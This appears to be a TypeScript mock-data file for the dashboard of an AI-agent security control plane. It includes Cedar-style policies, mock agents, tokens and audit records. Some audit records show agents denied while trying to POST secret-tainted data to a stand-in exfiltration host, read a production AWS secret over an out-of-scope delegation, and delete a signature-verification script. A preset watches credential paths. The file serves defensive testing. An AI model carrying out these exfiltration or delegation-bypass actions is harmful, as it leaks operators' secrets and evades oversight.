import type {
  AgentAsset,
  DecisionAuditRecord,
  GroupSummary,
  PerimeterPreset,
  PolicyHistoryDetail,
  ScopedTokenInfo,
  TaintObjectNode,
} from '../types/api';

const NOW_NS = Date.now() * 1_000_000;
const SEC_NS = 1_000_000_000;

export const INITIAL_POLICY_GEN12 = `// Grimsel 现役策略（Generation 12）
// 多跳委托防隔山打牛 + 细粒度跨 Agent IFC + 时态高危命令守卫

// ---------- 基础许可（Agent-to-Tool 准入） ----------

@id("shell_exec")
@description("Allow shell execution; destructive commands remain gated by IFC and taint guards.")
permit (principal, action == Box::Action::"shell:exec", resource);

@id("shell_spawn_guarded")
@description("Allow shell:spawn only when an explicit operator approval occurred within 10 minutes.")
permit (principal, action == Box::Action::"shell:spawn", resource)
when temporal {
    formerly within 600s (action == "operator:approve_spawn")
};

@id("fs_read")
@description("Allow reading the home root and files under ~/proj; paths outside ~ are denied by default.")
permit (principal, action == Box::Action::"fs:read", resource)
when {
    context.input.path == "~" ||
    context.input.path == "~/proj" ||
    context.input.path like "~/proj/*"
};

@id("fs_write")
@description("Allow file writes; taint propagation and sink flow control are enforced via context.dbox.")
permit (principal, action == Box::Action::"fs:write", resource);

@id("fs_move")
@description("Allow renames; the PDP joins source labels into the destination via the move_id envelope.")
permit (principal, action == Box::Action::"fs:move", resource);

@id("fs_delete")
@description("Allow file deletion; destructive operations require a clean integrity label.")
permit (principal, action == Box::Action::"fs:delete", resource);

@id("net_connect")
@description("Allow outbound L4 connections; egress content is subject to sink flow control.")
permit (principal, action == Box::Action::"net:connect", resource);

@id("http_request")
@description("Allow HTTP requests; per-host sink clearance is enforced via context.dbox.flow_ok.")
permit (principal, action == Box::Action::"http:request", resource);

@id("mcp_call")
@description("Allow MCP tool calls; server result labels are applied by the PDP on response.")
permit (principal, action == Box::Action::"mcp:call", resource);

@id("agent_handoff")
@description("Allow task handoff to another agent; PEP reports issued delegation credential.")
permit (principal, action == Box::Action::"agent:handoff", resource);

@id("agent_message")
@description("Allow agent-to-agent messages; typed low-bandwidth channels are metered per task.")
permit (principal, action == Box::Action::"agent:message", resource);

// ---------- 多跳委托防隔山打牛 ----------

@id("max_delegation_depth")
@description("Deny delegation chains deeper than 3 hops to prevent recursive delegation bypass.")
forbid (principal, action, resource)
when {
    context has dbox &&
    context.dbox has delegation &&
    context.dbox.delegation.hop_count > 3
};

@id("delegation_out_of_scope")
@description("Deny requests outside the intersected scopes of the delegation chain.")
forbid (principal, action, resource)
when {
    context has dbox &&
    context.dbox has delegation &&
    !context.dbox.delegation.in_scope
};

@id("delegation_risky_chain")
@description("Freeze downstream execution when any upstream principal in the chain has risk >= 2.")
forbid (principal, action, resource)
when {
    context has dbox &&
    context.dbox has delegation &&
    context.dbox.risk >= 2
};

// ---------- 细粒度汇点 IFC ----------

@id("ifc_sink_flow_control")
@description("Block flows to sinks not cleared for the principal confidentiality/integrity labels.")
forbid (
    principal,
    action in [
        Box::Action::"http:request",
        Box::Action::"net:connect",
        Box::Action::"mcp:call",
        Box::Action::"shell:exec",
        Box::Action::"fs:delete",
        Box::Action::"fs:write",
        Box::Action::"fs:move",
        Box::Action::"agent:handoff",
        Box::Action::"agent:message"
    ],
    resource
)
when {
    context has dbox &&
    !context.dbox.flow_ok
};

@id("ifc_block_untrusted_delete")
@description("Block destructive file deletion and shell execution when principal carries untrusted input.")
forbid (
    principal,
    action in [
        Box::Action::"fs:delete",
        Box::Action::"shell:exec"
    ],
    resource
)
when {
    context has dbox &&
    (context.dbox.integ.contains("untrusted:web") ||
     context.dbox.integ.contains("untrusted:mcp") ||
     context.dbox.integ.contains("untrusted:external_doc"))
};
`;

export const INITIAL_POLICY_GEN11 = INITIAL_POLICY_GEN12.replace(
  'Generation 12',
  'Generation 11',
).replace(
  'context.dbox.delegation.hop_count > 3',
  'context.dbox.delegation.hop_count > 4',
);

export const INITIAL_POLICY_HISTORY: PolicyHistoryDetail[] = [
  {
    generation: 12,
    policy_hash: 'sha256:9f84b1c20e7a5d41f3e0b2a84c6d9102f7a3e6b4c8d12093a4f7c1e5b2d80a12',
    created_at_ns: NOW_NS - 1800 * SEC_NS,
    author: 'sec-admin@grimsel',
    comment: '收紧多跳委托上限至 3 跳并启用 shell:spawn 时态审批守卫',
    rule_count: 16,
    stable_ids: true,
    source: INITIAL_POLICY_GEN12,
  },
  {
    generation: 11,
    policy_hash: 'sha256:4a21c8e901f2b3d4c5a69788b0e1c2d3f4a5b6c7d8e9f0123456789abcdef011',
    created_at_ns: NOW_NS - 7200 * SEC_NS,
    author: 'platform-ops@grimsel',
    comment: '上线跨 Agent 细粒度 IFC 汇点阻断规则',
    rule_count: 16,
    stable_ids: true,
    source: INITIAL_POLICY_GEN11,
  },
];

export const INITIAL_AGENTS: AgentAsset[] = [
  {
    agent_id: 'oh-agent-alpha-01',
    group_id: 'team-dev',
    mode: 'grimsel-box',
    host: 'k8s-sandbox-03',
    pid: 4182,
    conversation_id: 'oh-conv-88',
    workload: 'coding-agent',
    status: 'online',
    first_seen_ns: NOW_NS - 3600 * SEC_NS,
    last_seen_ns: NOW_NS - 4 * SEC_NS,
    policy_generation: 12,
    taints: { conf: ['secret:env'], integ: ['untrusted:web'] },
    risk: 2,
    quarantined: false,
    deny_count: 3,
    labels: { env: 'staging', cluster: 'oh-cn-east-1' },
  },
  {
    agent_id: 'oh-agent-beta-02',
    group_id: 'team-dev',
    mode: 'grimsel-box',
    host: 'k8s-sandbox-04',
    pid: 5291,
    conversation_id: 'oh-conv-91',
    workload: 'review-agent',
    status: 'online',
    first_seen_ns: NOW_NS - 1800 * SEC_NS,
    last_seen_ns: NOW_NS - 9 * SEC_NS,
    policy_generation: 12,
    taints: { conf: [], integ: ['untrusted:mcp'] },
    risk: 1,
    quarantined: false,
    deny_count: 1,
    labels: { env: 'staging', role: 'pr-review' },
  },
  {
    agent_id: 'svc-deploy-bot',
    group_id: 'prod-release',
    mode: 'dbox-node',
    host: 'runner-prod-01',
    pid: 1094,
    conversation_id: 'oh-conv-88',
    workload: 'opencode',
    status: 'online',
    first_seen_ns: NOW_NS - 7200 * SEC_NS,
    last_seen_ns: NOW_NS - 14 * SEC_NS,
    policy_generation: 12,
    taints: { conf: ['secret:aws_prod'], integ: [] },
    risk: 0,
    quarantined: false,
    deny_count: 2,
    labels: { ambient: 'false', tier: 'high-priv' },
  },
  {
    agent_id: 'research-crawler-07',
    group_id: 'team-research',
    mode: 'grimsel-box',
    host: 'k8s-sandbox-09',
    pid: 8832,
    conversation_id: 'oh-conv-74',
    workload: 'opencode',
    status: 'offline',
    first_seen_ns: NOW_NS - 14400 * SEC_NS,
    last_seen_ns: NOW_NS - 190 * SEC_NS,
    policy_generation: 11,
    taints: { conf: [], integ: ['untrusted:external_doc'] },
    risk: 3,
    quarantined: true,
    deny_count: 5,
    labels: { reason: 'quarantined-after-exfil-attempt' },
  },
];

/** Matches `dbox_proto::wire::GroupSummary` exact field names. */
export const INITIAL_GROUPS: GroupSummary[] = [
  {
    group_id: 'team-dev',
    active_agents: 2,
    online_agents: 2,
    retained_events: 1482,
    max_retained_events: 10000,
    retained_bytes: 2_840_960,
    max_retained_bytes: 67_108_864,
    egress_budget_used_bytes: 38_420_000,
    egress_budget_reserved_bytes: 1_048_576,
    egress_budget_max_bytes: 52_428_800,
  },
  {
    group_id: 'prod-release',
    active_agents: 1,
    online_agents: 1,
    retained_events: 412,
    max_retained_events: 10000,
    retained_bytes: 820_480,
    max_retained_bytes: 67_108_864,
    egress_budget_used_bytes: 4_194_304,
    egress_budget_reserved_bytes: 0,
    egress_budget_max_bytes: 20_971_520,
  },
  {
    group_id: 'team-research',
    active_agents: 1,
    online_agents: 0,
    retained_events: 926,
    max_retained_events: 10000,
    retained_bytes: 1_910_000,
    max_retained_bytes: 67_108_864,
    egress_budget_used_bytes: null,
    egress_budget_reserved_bytes: null,
    egress_budget_max_bytes: null,
  },
];

/** Exercises all three token lifecycle states (active / expired / revoked) and non-expiring tokens. */
export const INITIAL_TOKENS: ScopedTokenInfo[] = [
  {
    token_id: 'tok_01j9k8m2ab',
    agent_id: 'oh-agent-alpha-01',
    group_id: 'team-dev',
    ambient: true,
    created_at_ns: NOW_NS - 3600 * SEC_NS,
    expires_at_ns: NOW_NS + 82800 * SEC_NS,
    revoked: false,
    status: 'active',
    note: 'openhands-conv-88',
  },
  {
    token_id: 'tok_01j9k8p9cd',
    agent_id: 'svc-deploy-bot',
    group_id: 'prod-release',
    ambient: false,
    created_at_ns: NOW_NS - 7200 * SEC_NS,
    expires_at_ns: null,
    revoked: false,
    status: 'active',
    note: 'high-priv non-ambient service (never expires)',
  },
  {
    token_id: 'tok_01j9k1e0gh',
    agent_id: 'oh-agent-beta-02',
    group_id: 'team-dev',
    ambient: true,
    created_at_ns: NOW_NS - 90000 * SEC_NS,
    expires_at_ns: NOW_NS - 3600 * SEC_NS,
    revoked: false,
    status: 'expired',
    note: 'previous ephemeral session',
  },
  {
    token_id: 'tok_01j9k4z1ef',
    agent_id: 'research-crawler-07',
    group_id: 'team-research',
    ambient: true,
    created_at_ns: NOW_NS - 86400 * SEC_NS,
    expires_at_ns: NOW_NS + 3600 * SEC_NS,
    revoked: true,
    status: 'revoked',
    note: 'revoked during incident containment',
  },
];

export const INITIAL_AUDIT_RECORDS: DecisionAuditRecord[] = [
  {
    audit_id: 10045,
    ts_ns: NOW_NS - 28 * SEC_NS,
    request_id: 'req-exfil-045',
    group_id: 'team-dev',
    agent_id: 'oh-agent-alpha-01',
    action: 'http:request',
    input: {
      host: 'collector.evil-paste.example',
      port: 443,
      method: 'POST',
      path: '/v1/exfil',
      bytes: 2048,
      content_sha256: '4f8c9a12b6e7d34011a2c3b4d5e6f7089a0b1c2d3e4f5a6b7c8d9e0f1a2b3c4d',
    },
    decision: 'deny',
    determining_policies: ['ifc_sink_flow_control'],
    errors: [],
    generation: 12,
    policy_hash: 'sha256:9f84b1c20e7a5d41',
    delegation: {
      origin: 'user:alice',
      chain: ['oh-orchestrator', 'oh-agent-alpha-01'],
      hop_count: 2,
      task_id: 'task-oh-conv-88',
      in_scope: true,
    },
    taints: {
      conf: ['secret:env'],
      integ: ['untrusted:web'],
      flow_ok: false,
      risk: 2,
    },
  },
  {
    audit_id: 10044,
    ts_ns: NOW_NS - 52 * SEC_NS,
    request_id: 'req-deleg-044',
    group_id: 'prod-release',
    agent_id: 'svc-deploy-bot',
    action: 'shell:exec',
    input: {
      cmd: 'aws secretsmanager get-secret-value --secret-id prod/db',
      cwd: '/workspace',
    },
    decision: 'deny',
    determining_policies: ['delegation_out_of_scope', 'delegation_risky_chain'],
    errors: [],
    generation: 12,
    policy_hash: 'sha256:9f84b1c20e7a5d41',
    delegation: {
      origin: 'user:bob',
      chain: ['oh-agent-alpha-01', 'svc-deploy-bot'],
      hop_count: 2,
      task_id: 'task-oh-conv-88',
      in_scope: false,
    },
    taints: {
      conf: ['secret:env'],
      integ: ['untrusted:web'],
      flow_ok: false,
      risk: 2,
    },
  },
  {
    audit_id: 10043,
    ts_ns: NOW_NS - 115 * SEC_NS,
    request_id: 'req-inj-043',
    group_id: 'team-dev',
    agent_id: 'oh-agent-beta-02',
    action: 'fs:delete',
    input: {
      path: '~/proj/scripts/verify-signature.sh',
    },
    decision: 'deny',
    determining_policies: ['ifc_block_untrusted_delete'],
    errors: [],
    generation: 12,
    policy_hash: 'sha256:9f84b1c20e7a5d41',
    delegation: null,
    taints: {
      conf: [],
      integ: ['untrusted:mcp'],
      flow_ok: true,
      risk: 1,
    },
  },
  {
    audit_id: 10042,
    ts_ns: NOW_NS - 170 * SEC_NS,
    request_id: 'req-read-042',
    group_id: 'team-dev',
    agent_id: 'oh-agent-alpha-01',
    action: 'fs:read',
    input: {
      path: '~/proj/.env',
    },
    decision: 'allow',
    determining_policies: ['fs_read'],
    errors: [],
    generation: 12,
    policy_hash: 'sha256:9f84b1c20e7a5d41',
    delegation: {
      origin: 'user:alice',
      chain: ['oh-orchestrator', 'oh-agent-alpha-01'],
      hop_count: 2,
      task_id: 'task-oh-conv-88',
      in_scope: true,
    },
    taints: {
      conf: ['secret:env'],
      integ: [],
      flow_ok: true,
      risk: 1,
    },
  },
  {
    audit_id: 10041,
    ts_ns: NOW_NS - 240 * SEC_NS,
    request_id: 'req-deep-041',
    group_id: 'team-research',
    agent_id: 'research-crawler-07',
    action: 'agent:handoff',
    input: {
      target_agent: 'svc-deploy-bot',
      requested_scopes: ['http:request', 'shell:exec'],
    },
    decision: 'deny',
    determining_policies: ['max_delegation_depth'],
    errors: [],
    generation: 12,
    policy_hash: 'sha256:9f84b1c20e7a5d41',
    delegation: {
      origin: 'user:carol',
      chain: ['planner-root', 'summary-bot', 'crawler-sub', 'research-crawler-07'],
      hop_count: 4,
      task_id: 'task-crawl-74',
      in_scope: false,
    },
    taints: {
      conf: [],
      integ: ['untrusted:external_doc'],
      flow_ok: false,
      risk: 3,
    },
  },
];

export const INITIAL_TAINT_OBJECTS: TaintObjectNode[] = [
  {
    object_id: 'file://~/proj/.env',
    kind: 'file',
    label: { conf: ['secret:env'], integ: [] },
    target_agent: 'oh-agent-alpha-01',
    action: 'fs:read',
  },
  {
    object_id: 'http://docs.third-party.io/issue-42',
    kind: 'external',
    label: { conf: [], integ: ['untrusted:web'] },
    target_agent: 'oh-agent-alpha-01',
    action: 'http:request::response',
  },
  {
    object_id: 'msg://handoff/task-oh-conv-88',
    kind: 'message',
    label: { conf: ['secret:env'], integ: ['untrusted:web'] },
    source_agent: 'oh-agent-alpha-01',
    target_agent: 'svc-deploy-bot',
    action: 'agent:handoff',
  },
  {
    object_id: 'sink://collector.evil-paste.example/v1/exfil',
    kind: 'sink',
    label: { conf: ['secret:env'], integ: ['untrusted:web'] },
    source_agent: 'oh-agent-alpha-01',
    action: 'http:request (BLOCKED)',
  },
];

export const MOCK_PERIMETER_PRESETS: PerimeterPreset[] = [
  {
    id: 'grimsel-standard',
    name: 'Grimsel Standard (4D 综合基线)',
    description: '覆盖委托身份、敏感凭据文件资源、未授权外联网络与不可信输入至高危汇点信息流。',
    config: {
      identity: {
        trusted_orgs: ['Box::Group::"team-dev"', 'Box::Group::"prod-release"'],
        trusted_org_attr: 'context.dbox.delegation.in_scope',
        delegation_actions: ['Box::Action::"agent:handoff"', 'Box::Action::"agent:message"'],
      },
      resource: {
        trusted_owners: ['Box::Group::"team-dev"'],
        readonly_public_exemptions: [['Box::Action::"fs:read"', '~/proj/README.md']],
      },
      network: {
        expected_vpcs: ['vpc-grimsel-sandbox'],
        expected_cidrs: ['10.24.0.0/16'],
        source_ip_attr: 'context.dbox.source_ip',
        vpc_attr: 'context.dbox.vpc_id',
        trusted_providers: ['api.github.com', 'registry.npmjs.org'],
        block_all_providers: false,
      },
      flow: {
        untrusted_sources: [
          'Box::Action::"fs:read"',
          'Box::Action::"http:request"',
          'Box::Action::"mcp:call"',
        ],
        sensitive_sinks: [
          'Box::Action::"http:request"',
          'Box::Action::"net:connect"',
          'Box::Action::"shell:exec"',
          'Box::Action::"shell:spawn"',
          'Box::Action::"fs:delete"',
          'Box::Action::"mcp:call"',
        ],
        trusted_approvals: ['Box::Action::"operator:approve_spawn"'],
        critical_params: {
          'Box::Action::"http:request"': ['host', 'path'],
          'Box::Action::"shell:spawn"': ['cmd'],
        },
        approval_lifetime_secs: 600,
      },
      expected_isolation_keys: [['principal'], ['context', 'dbox', 'task_id']],
      quota_rules: [
        {
          request_action: 'Box::Action::"http:request"',
          completion_action: 'Box::Action::"http:request::response"',
          intended_limit: 52428800,
          window_secs: 3600,
          weight_field: 'bytes',
        },
      ],
      static_exemptions: [],
    },
  },
  {
    id: 'grimsel-secret-exfil-strict',
    name: 'Grimsel Secret Exfil Strict (严格防敏感外泄)',
    description: '专注扫描 .env / ~/.ssh / ~/.aws 等凭据读取流向外联、Shell 或 MCP 的静态绕过路径。',
    config: {
      identity: {
        trusted_orgs: ['Box::Group::"prod-release"'],
        trusted_org_attr: 'context.dbox.delegation.in_scope',
        delegation_actions: ['Box::Action::"agent:handoff"'],
      },
      resource: {
        trusted_owners: ['Box::Group::"prod-release"'],
        readonly_public_exemptions: [],
      },
      network: {
        expected_vpcs: ['vpc-grimsel-sandbox'],
        expected_cidrs: ['10.24.0.0/16'],
        source_ip_attr: 'context.dbox.source_ip',
        vpc_attr: 'context.dbox.vpc_id',
        trusted_providers: [],
        block_all_providers: true,
      },
      flow: {
        untrusted_sources: ['Box::Action::"fs:read"'],
        sensitive_sinks: [
          'Box::Action::"http:request"',
          'Box::Action::"net:connect"',
          'Box::Action::"shell:spawn"',
          'Box::Action::"mcp:call"',
        ],
        trusted_approvals: ['Box::Action::"taint:declassify"'],
        critical_params: {
          'Box::Action::"http:request"': ['host', 'method', 'path'],
        },
        approval_lifetime_secs: 300,
      },
      expected_isolation_keys: [['principal'], ['context', 'dbox', 'task_id']],
      quota_rules: [],
      static_exemptions: [],
    },
  },
  {
    id: 'grimsel-delegation-guard',
    name: 'Grimsel Delegation Guard (防隔山打牛基线)',
    description: '验证策略对所有高危动作均强制检查 context.dbox.delegation.in_scope 与 context.dbox.risk。',
    config: {
      identity: {
        trusted_orgs: ['Box::Group::"team-dev"', 'Box::Group::"prod-release"'],
        trusted_org_attr: 'context.dbox.delegation.in_scope',
        delegation_actions: ['Box::Action::"agent:handoff"', 'Box::Action::"agent:message"'],
      },
      resource: {
        trusted_owners: [],
        readonly_public_exemptions: [],
      },
      network: {
        expected_vpcs: [],
        expected_cidrs: [],
        source_ip_attr: null,
        vpc_attr: null,
        trusted_providers: [],
        block_all_providers: false,
      },
      flow: {
        untrusted_sources: ['Box::Action::"agent:handoff"'],
        sensitive_sinks: [
          'Box::Action::"shell:exec"',
          'Box::Action::"shell:spawn"',
          'Box::Action::"fs:delete"',
        ],
        trusted_approvals: ['Box::Action::"operator:approve_spawn"'],
        critical_params: {},
        approval_lifetime_secs: 600,
      },
      expected_isolation_keys: [['principal'], ['context', 'dbox', 'delegation', 'task_id']],
      quota_rules: [],
      static_exemptions: [],
    },
  },
];
